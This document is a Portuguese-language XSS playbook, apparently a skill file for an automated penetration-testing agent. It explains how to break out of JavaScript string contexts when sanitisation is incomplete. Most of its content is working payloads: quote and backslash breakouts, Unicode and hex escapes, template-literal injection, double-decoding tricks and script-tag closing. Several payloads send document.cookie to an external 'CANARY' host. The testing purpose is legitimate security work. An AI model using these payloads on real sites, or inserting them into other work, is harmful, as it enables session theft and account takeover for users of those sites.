---
title: XSS — Bypass de encoding em strings JavaScript
tags: [xss, bypass, encoding, javascript, escape, backslash, unicode, template-literal]
upstream: xss-skills-material/Bypass de codificação de caracteres em XSS em Javascripts.md
---

# XSS — bypass de encoding em strings JavaScript

> O caso mais comum de "sanitização quebrada": a aplicação HTML-encoda `< > "`
> mas esquece `'`, `\` ou backtick. O bypass é **geométrico**: depende de qual
> caractere fecha a string.

## Quando usar

- O canário cai dentro de um bloco `<script>` ou de um atributo `on*`.
- O HTML mostra `var q = 'xss93471'` / `var q = "xss93471"` / `` var q = `xss93471` ``.
- `<script>` direto está bloqueado, mas o contexto é JavaScript.

## 1. Descobrir o que é codificado

Envie `'"\`</` e observe o HTML. Monte a matriz:

| Cenário | `<>` | `"` | `'` | `\` | Técnica |
|---|---|---|---|---|---|
| A | encoded | encoded | encoded | encoded | Unicode escape / template |
| B | encoded | encoded | encoded | **não** | `\` quebra o escape |
| C | encoded | encoded | **não** | encoded | `'-alert(1)-'` |
| D | encoded | **não** | encoded | encoded | `"-alert(1)-"` |
| E | encoded | encoded | escapado | **não** | `\'-alert(1)//` |
| F | **não** | encoded | encoded | — | tag direta (`</script><script>`) |

## 2. Cenário C — `'` não escapado

O servidor usa `'` como delimitador e não trata apóstrofo:

```javascript
// servidor: var q = 'USER_INPUT';
// payload:  '-alert(93471)-'
// vira:     var q = ''-alert(93471)-'';
```

Variações:

```javascript
'-alert(93471)-'
';alert(93471);//
';alert(93471);var x='
'-fetch('https://CANARY/?c='+document.cookie)//
```

## 3. Cenário D — `"` não escapado

Mesma lógica, delimitador de aspas duplas:

```javascript
"-alert(93471)-"
";alert(93471);"
"-alert(93471)//
```

## 4. Cenário E — `'` escapado, `\` **não** escapado

O erro clássico: `str_replace("'", "\\'")` sem escapar `\` antes. Você injeta
seu próprio `\` para neutralizar o `\` do servidor:

```javascript
// input:   \'-alert(93471)//
// servidor: \\'-alert(93471)//
// JS lê:   '\\'  (string com um \) + '  (fecha) + -alert(93471) + //
```

Payloads:

```javascript
\'-alert(93471)//
\'-fetch('https://CANARY/?c='+document.cookie)//
\'-location='https://CANARY'//
\'-eval(String.fromCharCode(97,108,101,114,116,40,57,51,52,55,49,41))//
```

## 5. Cenário B — tudo escapado, menos `\`

Se `\` passa cru, use escapes de string que o parser JS resolve **depois**:

```javascript
\u0027-alert(93471)//      // \u0027 = '
\u0022-alert(93471)//      // \u0022 = "
\x27-alert(93471)//        // \x27 = '
\x22-alert(93471)//        // \x22 = "
```

Tabela útil:

| Char | Escape |
|---|---|
| `'` | `\u0027` / `\x27` |
| `"` | `\u0022` / `\x22` |
| `\` | `\u005c` |
| `/` | `\u002f` |
| `(` `)` | `\u0028` `\u0029` |
| `.` | `\u002e` |
| espaço | `\u0020` |

Exemplo com parênteses também filtrados:

```javascript
\u0027-fetch\u0028\u0027https:\u002f\u002fCANARY\u0027\u0029//
```

## 6. Template literal (backtick)

Se `` ` `` não é filtrado e a string usa template literal:

```javascript
// servidor: var q = `USER_INPUT`;
// payload:  ${alert(93471)}
```

Variações:

```javascript
${alert(93471)}
${fetch('https://CANARY/?c='+document.cookie)}
${alert`93471`}
${Function`alert\`93471\``}
```

## 7. Quebra de linha

Strings JS (com aspas) não aceitam `\n` literal. Se o servidor não escapa a
quebra, ela quebra a string:

```
input: %0aalert(93471)%0a'
resultado:
var q = '
alert(93471)
'';
```

Menos confiável (quebra o resto da página); prefira `\` ou `'`.

## 8. Dupla decodificação

Quando a aplicação decodifica URL duas vezes, o `\` pode ser injetado **depois**
do escaping:

```
%255c%27-alert(93471)%2f%2f
→ 1ª decodificação: %5c'-alert(93471)//
→ escaping não vê \ literal, não escapa
→ 2ª decodificação: \'-alert(93471)//
```

## 9. Quebrar o bloco `<script>`

Se `<` e `>` passam crus, não precisa de string: feche o bloco.

```html
</script><script>alert(93471)</script>
```

## Evidência mínima (`record_finding`)

- `evidence`: o trecho do `<script>` renderizado, mostrando a string quebrada e
  a expressão executável.
- `control_evidence`: o mesmo input sem payload, mostrando a string íntegra.
- `reproduction`: incluir o **encoding exato** (raw, `%27`, `%255c`) que
  funcionou.

## Cobertura (`record_coverage`)

- `matriz-encoding` — quais caracteres são codificados/escapados?
- `string-js` — qual delimitador (`'`, `"`, backtick)?
- `unicode-escape` — `\uXXXX` funciona?
- `double-decode` — dupla decodificação necessária?

## Falsos positivos e kill signals

- Você quebrou a string mas o resultado é `SyntaxError` e o resto do script não
  executa → sem execução (a menos que consiga manter sintaxe válida).
- `\u0027` refletido mas o servidor também escapa `\` → literal, não executa.
- Reflexo dentro de `JSON.parse` de um corpo `application/json` que não é
  avaliado como JS.
- Contexto é atributo `on*` mas o valor é sanitizado no cliente.

## Orçamento e parada

- A matriz de encoding é a etapa que decide tudo: 1 requisição por caractere é
  suficiente.
- Se o cenário é G (tudo codificado e `\` bloqueado), pare: registre a
  limitação em vez de tentar dezenas de payloads.
